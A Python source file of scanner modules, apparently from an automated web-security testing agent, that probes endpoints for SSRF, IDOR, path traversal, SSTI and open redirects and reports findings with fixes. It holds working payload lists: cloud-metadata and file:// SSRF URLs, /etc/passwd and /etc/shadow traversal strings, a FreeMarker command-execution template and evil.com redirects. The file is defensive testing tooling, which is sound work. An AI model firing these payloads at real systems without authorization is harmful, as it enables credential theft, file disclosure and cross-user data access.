"""
Enhancement Modules: SSRF, IDOR, Path Traversal, SSTI, Open Redirect

These modules cover the additional vuln types beyond the base four.
"""
import logging
import re
import time
from typing import Optional
from urllib.parse import urlparse

from core.config import AgentConfig
from core.models import Finding
from core.target import Endpoint, Parameter
from modules.base import BaseModule, ExploitResult
from reasoning.hypotheses import Hypothesis

logger = logging.getLogger(__name__)


# ─── SSRF ────────────────────────────────────────────────────────────────────

SSRF_CANARY_HOST = "169.254.169.254"   # AWS metadata; also detected via time delay
SSRF_PAYLOADS = [
    f"http://{SSRF_CANARY_HOST}/latest/meta-data/",
    f"http://{SSRF_CANARY_HOST}/",
    "http://localhost/",
    "http://127.0.0.1/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://internal/",
    "dict://127.0.0.1:6379/",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_PING",
]
SSRF_URL_PARAM_NAMES = {"url", "uri", "path", "src", "source", "dest", "redirect",
                         "href", "link", "file", "host", "webhook", "callback", "target"}
SSRF_SUCCESS_PATTERNS = [
    re.compile(r"ami-id", re.I),           # AWS metadata
    re.compile(r"root:.*:/bin/", re.I),    # /etc/passwd
    re.compile(r"\+PONG", re.I),           # Redis
    re.compile(r"instance-id", re.I),
]


class SSRFModule(BaseModule):
    MODULE_NAME = "ssrf"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        result = ExploitResult(attempted=1)

        with self._client() as client:
            for param in endpoint.parameters:
                if param.name.lower() not in SSRF_URL_PARAM_NAMES:
                    continue
                for payload in SSRF_PAYLOADS[:5]:
                    url = endpoint.with_param(param.name, payload)
                    start = time.time()
                    resp = self._request(client, endpoint.method, url)
                    elapsed = time.time() - start

                    if not resp:
                        continue
                    # Success: got metadata or file content
                    for pattern in SSRF_SUCCESS_PATTERNS:
                        if pattern.search(resp.text):
                            result.finding = Finding(
                                vuln_type="ssrf",
                                title=f"SSRF via `{param.name}` — internal resource fetched",
                                endpoint=endpoint.url,
                                http_method=endpoint.method,
                                parameter=param.name,
                                payload=payload,
                                evidence=resp.text[:400],
                                description=(
                                    f"The parameter `{param.name}` accepts a URL that the server fetches. "
                                    f"By supplying `{payload}`, we retrieved internal cloud metadata or "
                                    f"local filesystem content, confirming Server-Side Request Forgery."
                                ),
                                suggested_fix=(
                                    "Validate and allowlist permitted URL schemes and hosts. Block "
                                    "requests to RFC1918 ranges, 169.254.x.x, and loopback addresses. "
                                    "Use a dedicated HTTP client that enforces these restrictions."
                                ),
                                confidence=0.96,
                                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
                            )
                            result.requests_fired = self._requests_fired
                            return result

        result.requests_fired = self._requests_fired
        return result


# ─── IDOR ─────────────────────────────────────────────────────────────────────

class IDORModule(BaseModule):
    MODULE_NAME = "idor"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        result = ExploitResult(attempted=1)

        with self._client() as client:
            # Find numeric or UUID path/query params
            for param in endpoint.parameters:
                if not (param.inferred_type in ("integer", "uuid")):
                    continue
                finding = self._test_idor(client, endpoint, param)
                if finding:
                    result.finding = finding
                    break

            # Also check path segments
            finding = self._test_path_idor(client, endpoint)
            if finding:
                result.finding = finding

        result.requests_fired = self._requests_fired
        return result

    def _test_idor(self, client, endpoint: Endpoint, param: Parameter) -> Optional[Finding]:
        # Get baseline response with the existing value
        baseline = self._request(client, endpoint.method, endpoint.url)
        if not baseline or baseline.status_code != 200:
            return None

        # Try adjacent IDs
        try:
            base_id = int(param.value_sample)
            test_ids = [base_id - 1, base_id + 1, 1, 2, 100]
        except (ValueError, TypeError):
            # UUID: generate slightly different UUID
            test_ids = ["00000000-0000-0000-0000-000000000001",
                        "00000000-0000-0000-0000-000000000002"]

        for test_id in test_ids:
            if str(test_id) == param.value_sample:
                continue
            test_url = endpoint.with_param(param.name, str(test_id))
            resp = self._request(client, endpoint.method, test_url)
            if resp and resp.status_code == 200 and len(resp.content) > 50:
                # Different user's data returned
                if resp.text != baseline.text:
                    return Finding(
                        vuln_type="idor",
                        title=f"IDOR via `{param.name}` — cross-user data access",
                        endpoint=endpoint.url,
                        http_method=endpoint.method,
                        parameter=param.name,
                        payload=str(test_id),
                        evidence=(
                            f"Request with {param.name}={test_id} returned HTTP 200 "
                            f"({len(resp.content)} bytes) with different content than the "
                            f"baseline request with {param.name}={param.value_sample}."
                        ),
                        description=(
                            f"The `{param.name}` parameter is used to look up a resource "
                            f"without verifying the requesting user owns it. By substituting "
                            f"another user's ID, their data was returned."
                        ),
                        suggested_fix=(
                            f"Add an ownership check: verify `resource.owner_id == current_user.id` "
                            f"before returning data. Use UUIDs instead of sequential integers to "
                            f"reduce guessability (defense-in-depth only — authorization is the fix)."
                        ),
                        confidence=0.85,
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
                    )
        return None

    def _test_path_idor(self, client, endpoint: Endpoint) -> Optional[Finding]:
        """Detect IDOR in URL path segments like /api/users/123."""
        path = endpoint.path
        import re
        # Find numeric segment
        match = re.search(r'/(\d+)(?:/|$)', path)
        if not match:
            return None
        original_id = match.group(1)
        for test_id in [str(int(original_id) + 1), "1", "2"]:
            new_path = path.replace(f"/{original_id}/", f"/{test_id}/").replace(
                f"/{original_id}", f"/{test_id}"
            )
            new_url = endpoint.base_url + new_path
            resp = self._request(client, endpoint.method, new_url)
            if resp and resp.status_code == 200 and len(resp.content) > 50:
                return Finding(
                    vuln_type="idor",
                    title=f"IDOR via path segment — cross-user resource access",
                    endpoint=endpoint.url,
                    http_method=endpoint.method,
                    payload=new_url,
                    evidence=f"HTTP 200 — {len(resp.content)} bytes returned for ID {test_id}",
                    description=(
                        f"Replacing the ID `{original_id}` with `{test_id}` in the URL path "
                        f"returned another user's resource without authorization."
                    ),
                    suggested_fix="Verify resource ownership on every object-level operation.",
                    confidence=0.75,
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
                )
        return None


# ─── Path Traversal ────────────────────────────────────────────────────────────

PATH_TRAVERSAL_PAYLOADS = [
    "../../../../etc/passwd",
    "../../../../etc/shadow",
    "..\\..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
    "/etc/passwd",
]
TRAVERSAL_SUCCESS = re.compile(r"root:.*:/bin/|daemon:.*:/usr", re.I)
TRAVERSAL_PARAM_NAMES = {"file", "filename", "path", "filepath", "page", "include",
                          "template", "view", "doc", "document", "load", "read"}


class PathTraversalModule(BaseModule):
    MODULE_NAME = "path_traversal"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        result = ExploitResult(attempted=1)

        with self._client() as client:
            for param in endpoint.parameters:
                if param.name.lower() not in TRAVERSAL_PARAM_NAMES:
                    continue
                for payload in PATH_TRAVERSAL_PAYLOADS:
                    url = endpoint.with_param(param.name, payload)
                    resp = self._request(client, endpoint.method, url)
                    if resp and TRAVERSAL_SUCCESS.search(resp.text):
                        result.finding = Finding(
                            vuln_type="path_traversal",
                            title=f"Path traversal via `{param.name}` — /etc/passwd read",
                            endpoint=endpoint.url,
                            http_method=endpoint.method,
                            parameter=param.name,
                            payload=payload,
                            evidence=resp.text[:300],
                            description=(
                                f"The parameter `{param.name}` is used to read files from disk. "
                                f"By injecting `{payload}`, the contents of `/etc/passwd` were returned, "
                                f"confirming unrestricted file system access."
                            ),
                            suggested_fix=(
                                "Resolve all file paths to their canonical form and verify they remain "
                                "within an allowlisted base directory. Never construct file paths "
                                "directly from user input."
                            ),
                            confidence=0.98,
                            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                        )
                        result.requests_fired = self._requests_fired
                        return result

        result.requests_fired = self._requests_fired
        return result


# ─── SSTI ─────────────────────────────────────────────────────────────────────

SSTI_PROBE = "{{7*7}}"
SSTI_SUCCESS = re.compile(r"\b49\b")
SSTI_DEEP_PAYLOADS = {
    "jinja2": "{{config.items()}}",
    "twig": "{{7*'7'}}",
    "freemarker": "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
}
SSTI_PARAM_NAMES = {"name", "title", "message", "body", "content", "template",
                     "subject", "text", "greeting", "msg"}


class SSTIModule(BaseModule):
    MODULE_NAME = "ssti"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        result = ExploitResult(attempted=1)

        with self._client() as client:
            for param in endpoint.parameters:
                if param.name.lower() not in SSTI_PARAM_NAMES:
                    continue
                url = endpoint.with_param(param.name, SSTI_PROBE)
                resp = self._request(client, endpoint.method, url)
                if resp and SSTI_SUCCESS.search(resp.text):
                    result.finding = Finding(
                        vuln_type="ssti",
                        title=f"Server-Side Template Injection via `{param.name}`",
                        endpoint=endpoint.url,
                        http_method=endpoint.method,
                        parameter=param.name,
                        payload=SSTI_PROBE,
                        evidence=f"Payload `{SSTI_PROBE}` evaluated to 49 in response",
                        description=(
                            f"The parameter `{param.name}` is rendered through a server-side "
                            f"template engine without sanitization. The arithmetic expression "
                            f"`{{{{7*7}}}}` was evaluated and returned `49`, confirming SSTI. "
                            f"This can typically be escalated to Remote Code Execution."
                        ),
                        suggested_fix=(
                            "Never pass user input directly to template render functions. "
                            "If dynamic templates are required, use a sandboxed template environment "
                            "and maintain a strict allowlist of allowed operations."
                        ),
                        confidence=0.97,
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                    )
                    result.requests_fired = self._requests_fired
                    return result

        result.requests_fired = self._requests_fired
        return result


# ─── Open Redirect ─────────────────────────────────────────────────────────────

REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "/\\evil.com",
    "https://evil.com%09",
    "https://trusted.com@evil.com",
]
REDIRECT_PARAM_NAMES = {"redirect", "redirect_uri", "redirect_url", "next",
                          "return", "returnto", "return_to", "url", "goto", "target"}


class OpenRedirectModule(BaseModule):
    MODULE_NAME = "open_redirect"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        result = ExploitResult(attempted=1)

        with self._client() as client:
            for param in endpoint.parameters:
                if param.name.lower() not in REDIRECT_PARAM_NAMES:
                    continue
                for payload in REDIRECT_PAYLOADS:
                    url = endpoint.with_param(param.name, payload)
                    # Don't follow redirects — we want to see the Location header
                    try:
                        resp = client.request(
                            endpoint.method, url,
                            follow_redirects=False,
                            timeout=self.config.request_timeout,
                        )
                        self._requests_fired += 1
                    except Exception:
                        continue

                    if resp and resp.status_code in (301, 302, 303, 307, 308):
                        location = resp.headers.get("location", "")
                        if "evil.com" in location:
                            result.finding = Finding(
                                vuln_type="open_redirect",
                                title=f"Open redirect via `{param.name}`",
                                endpoint=endpoint.url,
                                http_method=endpoint.method,
                                parameter=param.name,
                                payload=payload,
                                evidence=f"HTTP {resp.status_code} Location: {location}",
                                description=(
                                    f"The `{param.name}` parameter controls the redirect destination "
                                    f"without validation. An attacker can craft a link to this trusted "
                                    f"domain that redirects users to a phishing site."
                                ),
                                suggested_fix=(
                                    "Validate redirect URLs against an allowlist of trusted domains. "
                                    "Never trust user-supplied URLs for redirects. Prefer relative paths only."
                                ),
                                confidence=0.90,
                                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
                            )
                            result.requests_fired = self._requests_fired
                            return result

        result.requests_fired = self._requests_fired
        return result
